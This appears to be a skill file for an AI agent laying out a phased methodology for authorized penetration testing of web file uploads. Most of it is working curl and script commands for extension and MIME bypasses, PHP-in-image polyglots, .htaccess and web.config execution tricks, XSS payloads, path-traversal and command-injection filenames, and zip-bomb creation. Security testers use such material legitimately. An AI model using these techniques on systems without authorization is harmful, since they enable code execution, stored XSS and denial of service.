---
name: file-upload-testing-methodology
description: >
  Structured file upload testing: extension validation bypass, MIME type
  testing, magic byte manipulation, polyglot files, storage location testing,
  filename injection, size limit testing. Use when performing systematic file
  upload security testing.
---

# File Upload Testing Methodology

## Purpose

Provide a structured methodology for testing file upload functionality in
web applications. This skill covers extension validation bypass, MIME type
manipulation, magic byte techniques, polyglot file creation, storage
analysis, filename injection, and size limit testing to identify upload
vulnerabilities that can lead to remote code execution or other attacks.

## Prerequisites

- Burp Suite or Caido for request interception and modification
- ExifTool for metadata manipulation
- Hex editor (hexedit, xxd, or HxD)
- ImageMagick for image manipulation
- Python 3.x for script-based testing
- cURL for command-line upload testing
- Test files of various formats (images, documents, archives)
- Written authorization for file upload testing

## Core Workflow

### Phase 1 — Upload Functionality Mapping

Identify all file upload endpoints and their constraints.

```bash
# Discover upload endpoints
for path in /upload /api/upload /api/v1/upload /api/files /files/upload \
  /media/upload /images/upload /documents/upload /attachments /import; do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    -F "file=@/dev/null" https://target.example$path)
  [ "$CODE" != "404" ] && echo "$CODE $path"
done

# Test upload with a simple text file
echo "test content" > test.txt
curl -s -X POST https://target.example/upload \
  -F "file=@test.txt" \
  -H "Authorization: Bearer $TOKEN" | jq .

# Document upload constraints shown in the UI:
# - Allowed file types (extensions)
# - Maximum file size
# - Maximum number of files
# - File naming restrictions

# Test what information the response reveals
curl -s -X POST https://target.example/upload \
  -F "file=@test.txt" \
  -H "Authorization: Bearer $TOKEN" | jq '{path: .path, url: .url, filename: .filename}'

# Check if uploaded files are directly accessible
UPLOAD_URL=$(curl -s -X POST https://target.example/upload \
  -F "file=@test.txt" -H "Authorization: Bearer $TOKEN" | jq -r '.url')
curl -s "$UPLOAD_URL" | head -5

# Determine storage backend (local filesystem, S3, Azure Blob, etc.)
curl -sI "$UPLOAD_URL" | grep -iE "server|x-amz|x-ms|x-goog"
```

### Phase 2 — Extension Validation Bypass

Test file extension filtering for weaknesses.

```bash
# Create a PHP test file
echo '<?php echo "upload-test-success"; ?>' > test.php

# Direct upload attempt
curl -s -X POST https://target.example/upload \
  -F "file=@test.php" -H "Authorization: Bearer $TOKEN" | jq .

# Alternative extension bypass attempts
for ext in php php3 php4 php5 php7 pht phtml phar phps; do
  cp test.php "test.$ext"
  RESP=$(curl -s -X POST https://target.example/upload \
    -F "file=@test.$ext" -H "Authorization: Bearer $TOKEN")
  echo "$ext: $(echo $RESP | jq -r '.message // .error // .url' 2>/dev/null)"
done

# Case variation bypass
for ext in PHP Php pHp PHp pHP phP PhP; do
  cp test.php "test.$ext"
  RESP=$(curl -s -X POST https://target.example/upload \
    -F "file=@test.$ext" -H "Authorization: Bearer $TOKEN")
  echo "$ext: $(echo $RESP | jq -r '.message // .error // .url' 2>/dev/null)"
done

# Double extension bypass
for ext in php.jpg php.png php.gif php.txt jpg.php; do
  cp test.php "test.$ext"
  RESP=$(curl -s -X POST https://target.example/upload \
    -F "file=@test.$ext" -H "Authorization: Bearer $TOKEN")
  echo "$ext: $(echo $RESP | jq -r '.message // .error // .url' 2>/dev/null)"
done

# Null byte bypass (for older systems)
cp test.php "test.php%00.jpg"
curl -s -X POST https://target.example/upload \
  -F "file=@test.php%00.jpg" -H "Authorization: Bearer $TOKEN" | jq .

# Trailing characters bypass
for suffix in "." ".." "..." " " "%20" "%0a" "%0d%0a" "::$DATA"; do
  FILENAME="test.php${suffix}"
  curl -s -X POST https://target.example/upload \
    -F "file=@test.php;filename=${FILENAME}" \
    -H "Authorization: Bearer $TOKEN" | jq .
  echo "Tried: $FILENAME"
done

# .htaccess upload (Apache-specific)
echo "AddType application/x-httpd-php .jpg" > .htaccess
curl -s -X POST https://target.example/upload \
  -F "file=@.htaccess" -H "Authorization: Bearer $TOKEN" | jq .

# web.config upload (IIS-specific)
cat > web.config << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<configuration>
  <system.webServer>
    <handlers>
      <add name="PHP" path="*.jpg" verb="*" modules="FastCgiModule"
        scriptProcessor="C:\PHP\php-cgi.exe" resourceType="Unspecified"/>
    </handlers>
  </system.webServer>
</configuration>
EOF
curl -s -X POST https://target.example/upload \
  -F "file=@web.config" -H "Authorization: Bearer $TOKEN" | jq .
```

### Phase 3 — MIME Type and Content-Type Manipulation

Bypass content-type based validation.

```bash
# Upload with mismatched Content-Type
# PHP file with image MIME type
curl -s -X POST https://target.example/upload \
  -F "file=@test.php;type=image/jpeg" \
  -H "Authorization: Bearer $TOKEN" | jq .

# Test various MIME type overrides
for mime in "image/jpeg" "image/png" "image/gif" "application/octet-stream" \
  "text/plain" "application/pdf"; do
  RESP=$(curl -s -X POST https://target.example/upload \
    -F "file=@test.php;type=$mime;filename=test.php" \
    -H "Authorization: Bearer $TOKEN")
  echo "$mime: $(echo $RESP | jq -r '.message // .error // .url' 2>/dev/null)"
done

# Intercept and modify Content-Type in proxy
# In Burp Suite:
# 1. Upload legitimate image
# 2. Intercept the request
# 3. Replace file content with PHP code
# 4. Keep Content-Type as image/jpeg
# 5. Forward the request

# Test Content-Type in multipart boundary
# Modify the Content-Disposition and Content-Type within the multipart body
python3 -c "
import requests

url = 'https://target.example/upload'
headers = {'Authorization': 'Bearer TOKEN'}

# Craft multipart with mismatched types
files = {
    'file': ('test.jpg', open('test.php', 'rb'), 'image/jpeg')
}
resp = requests.post(url, files=files, headers=headers)
print(resp.text)
"
```

### Phase 4 — Magic Byte and Polyglot File Techniques

Bypass content validation that checks file signatures.

```bash
# Add JPEG magic bytes to PHP file
printf '\xff\xd8\xff\xe0' > polyglot.php.jpg
cat test.php >> polyglot.php.jpg
curl -s -X POST https://target.example/upload \
  -F "file=@polyglot.php.jpg" -H "Authorization: Bearer $TOKEN" | jq .

# Add GIF magic bytes to PHP file
printf 'GIF89a' > polyglot.php.gif
cat test.php >> polyglot.php.gif
curl -s -X POST https://target.example/upload \
  -F "file=@polyglot.php.gif" -H "Authorization: Bearer $TOKEN" | jq .

# Add PNG magic bytes
printf '\x89PNG\r\n\x1a\n' > polyglot.php.png
cat test.php >> polyglot.php.png

# Create a valid JPEG with embedded PHP in EXIF comment
cp legitimate.jpg payload.jpg
exiftool -Comment='<?php echo "rce-test"; ?>' payload.jpg
curl -s -X POST https://target.example/upload \
  -F "file=@payload.jpg" -H "Authorization: Bearer $TOKEN" | jq .

# Create polyglot PDF
python3 -c "
# Minimal PDF with embedded content
pdf = b'%PDF-1.0\n1 0 obj<</Pages 2 0 R>>endobj\n'
pdf += b'2 0 obj<</Kids[3 0 R]/Count 1>>endobj\n'
pdf += b'3 0 obj<</MediaBox[0 0 3 3]>>endobj\n'
pdf += b'trailer<</Root 1 0 R>>'
with open('polyglot.pdf', 'wb') as f:
    f.write(pdf)
"

# Create SVG with JavaScript (XSS via upload)
cat > payload.svg << 'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" onload="alert('XSS')">
  <rect width="100" height="100"/>
</svg>
EOF
curl -s -X POST https://target.example/upload \
  -F "file=@payload.svg" -H "Authorization: Bearer $TOKEN" | jq .

# HTML file upload (stored XSS)
cat > payload.html << 'EOF'
<html><body><script>alert(document.domain)</script></body></html>
EOF
curl -s -X POST https://target.example/upload \
  -F "file=@payload.html" -H "Authorization: Bearer $TOKEN" | jq .

# Verify the uploaded file is served with correct Content-Type
curl -sI "$UPLOAD_URL" | grep -i content-type
# If SVG/HTML is served as their native type, XSS is likely
```

### Phase 5 — Filename Injection and Path Traversal

Test filename handling for injection vulnerabilities.

```bash
# Path traversal in filename
for name in "../../../etc/passwd" "..%2f..%2f..%2fetc%2fpasswd" \
  "....//....//....//etc/passwd" "../test.php" "../../test.php"; do
  curl -s -X POST https://target.example/upload \
    -F "file=@test.txt;filename=$name" \
    -H "Authorization: Bearer $TOKEN" | jq .
  echo "Tried: $name"
done

# Special characters in filename
for name in 'test;id.txt' 'test|id.txt' 'test$(id).txt' 'test`id`.txt' \
  'test&id.txt' "test'id.txt" 'test"id.txt' 'test<img>.txt'; do
  curl -s -X POST https://target.example/upload \
    -F "file=@test.txt;filename=$name" \
    -H "Authorization: Bearer $TOKEN" | jq .
  echo "Tried: $name"
done

# Unicode characters in filename
for name in "test\u202Ephp.txt" "test%ef%bc%ae.txt" "test%c0%ae%c0%ae.txt"; do
  curl -s -X POST https://target.example/upload \
    -F "file=@test.txt;filename=$name" \
    -H "Authorization: Bearer $TOKEN" | jq .
  echo "Tried: $name"
done

# Very long filename (buffer overflow attempt)
LONGNAME=$(python3 -c "print('A' * 500 + '.txt')")
curl -s -X POST https://target.example/upload \
  -F "file=@test.txt;filename=$LONGNAME" \
  -H "Authorization: Bearer $TOKEN" | jq .

# Filename with null byte
curl -s -X POST https://target.example/upload \
  -F "file=@test.php;filename=test.php%00.jpg" \
  -H "Authorization: Bearer $TOKEN" | jq .

# Check if filename is reflected in response (XSS in filename)
curl -s -X POST https://target.example/upload \
  -F "file=@test.txt;filename=<script>alert(1)</script>.txt" \
  -H "Authorization: Bearer $TOKEN" | grep -c "script"
```

### Phase 6 — Size and Rate Limit Testing

Test upload size limits and resource consumption.

```bash
# Test file size limits
for size in 1K 100K 1M 5M 10M 50M 100M 500M; do
  dd if=/dev/zero of=test_${size}.bin bs=1 count=0 seek=$size 2>/dev/null
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/upload \
    -F "file=@test_${size}.bin" \
    -H "Authorization: Bearer $TOKEN")
  echo "Size $size: HTTP $CODE"
  rm test_${size}.bin
done

# Test Content-Length header manipulation
# Claim large size but send small payload (or vice versa)
curl -s -X POST https://target.example/upload \
  -H "Content-Length: 999999999" \
  -F "file=@test.txt" \
  -H "Authorization: Bearer $TOKEN" | jq .

# Zip bomb / decompression bomb test (authorized testing only)
python3 -c "
import zipfile, os
# Create a small file that expands massively
with open('zero.txt', 'w') as f:
    f.write('0' * 10000000)
with zipfile.ZipFile('bomb.zip', 'w', zipfile.ZIP_DEFLATED) as z:
    z.write('zero.txt')
os.remove('zero.txt')
print('Zip bomb created: bomb.zip')
"

# Multiple simultaneous uploads (rate limiting test)
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "Upload $i: %{http_code}\n" -X POST \
    https://target.example/upload \
    -F "file=@test.txt" \
    -H "Authorization: Bearer $TOKEN" &
done
wait

# Test upload quota / storage limits per user
for i in $(seq 1 100); do
  CODE=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    https://target.example/upload \
    -F "file=@test.txt;filename=file_$i.txt" \
    -H "Authorization: Bearer $TOKEN")
  echo "Upload $i: HTTP $CODE"
  [ "$CODE" = "429" ] || [ "$CODE" = "507" ] && break
done
```

### Phase 7 — Post-Upload Analysis and Reporting

Verify uploaded file handling and document findings.

```bash
# Check if uploaded files are executable
curl -s "https://target.example/uploads/test.php" | head -10
# If PHP code executes, this is a critical RCE finding

# Check Content-Type and Content-Disposition on served files
curl -sI "https://target.example/uploads/test.jpg"
# Should serve with: Content-Type: image/jpeg
# Should include: Content-Disposition: attachment (or appropriate)
# Should NOT serve as: text/html or application/x-httpd-php

# Check for directory listing on upload directory
curl -s "https://target.example/uploads/" | head -20

# Verify uploaded files are not accessible without authentication
curl -s -o /dev/null -w "%{http_code}" "https://target.example/uploads/test.txt"

# Check if antivirus/malware scanning is performed
# Upload EICAR test file
echo 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' > eicar.txt
curl -s -X POST https://target.example/upload \
  -F "file=@eicar.txt" -H "Authorization: Bearer $TOKEN" | jq .

# Check if image processing is performed (ImageMagick vulns)
# Upload crafted image to test for ImageTragick
cat > imagetragick.svg << 'EOF'
<?xml version="1.0" standalone="no"?>
<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd">
<svg width="640px" height="480px">
<text x="0" y="20">ImageTragick test</text>
</svg>
EOF
```

## Quick Reference

| Bypass Technique     | Tool/Method                | Target Validation         |
|----------------------|----------------------------|---------------------------|
| Extension variants   | curl, Burp                 | Extension blacklist       |
| Double extension     | curl filename param        | Single extension check    |
| MIME type mismatch   | curl -F type= modifier     | Content-Type check        |
| Magic bytes prepend  | printf + cat               | File signature check      |
| EXIF injection       | exiftool                   | Image-only validation     |
| SVG with JS          | SVG file upload            | Image upload allowing SVG |
| Path traversal       | filename manipulation      | Filename sanitization     |
| Null byte            | %00 in filename            | Extension after null      |
| .htaccess upload     | Apache config file         | No config file filter     |
| Polyglot files       | Manual byte crafting       | Multi-layer validation    |

## Recommended Tools

| Tool | Purpose | Install |
|------|---------|---------|
| **Burp Suite** | Intercepting proxy for upload manipulation | `apt install burpsuite` |
| **weevely** | PHP web shell generator and handler | `apt install weevely` |
| **ffuf** | Fuzzing upload endpoints and bypasses | `apt install ffuf` |
| **exiftool** | Embed payloads in image metadata | `apt install libimage-exiftool-perl` |
| **nuclei** | File upload vulnerability templates | `go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest` |

> See `/skills/00-tools-reference/SKILL.md` for full tool documentation.

## Constraints

- File upload testing may leave artifacts on the server — coordinate cleanup
- Zip bomb testing can cause denial of service — only test with explicit authorization
- RCE verification should use harmless payloads (echo test, not reverse shells in production)
- Server-side image processing tests may crash the application — coordinate timing
- Large file uploads consume server resources — do not overload production systems
- Path traversal tests may overwrite server files — use read-only payloads first
- SVG/HTML uploads for XSS testing need the file to be served back to verify impact
- Always clean up uploaded test files after the assessment
- Do not upload actual malware; use EICAR test files for AV testing
- Report all bypass vectors even if they don't lead to code execution
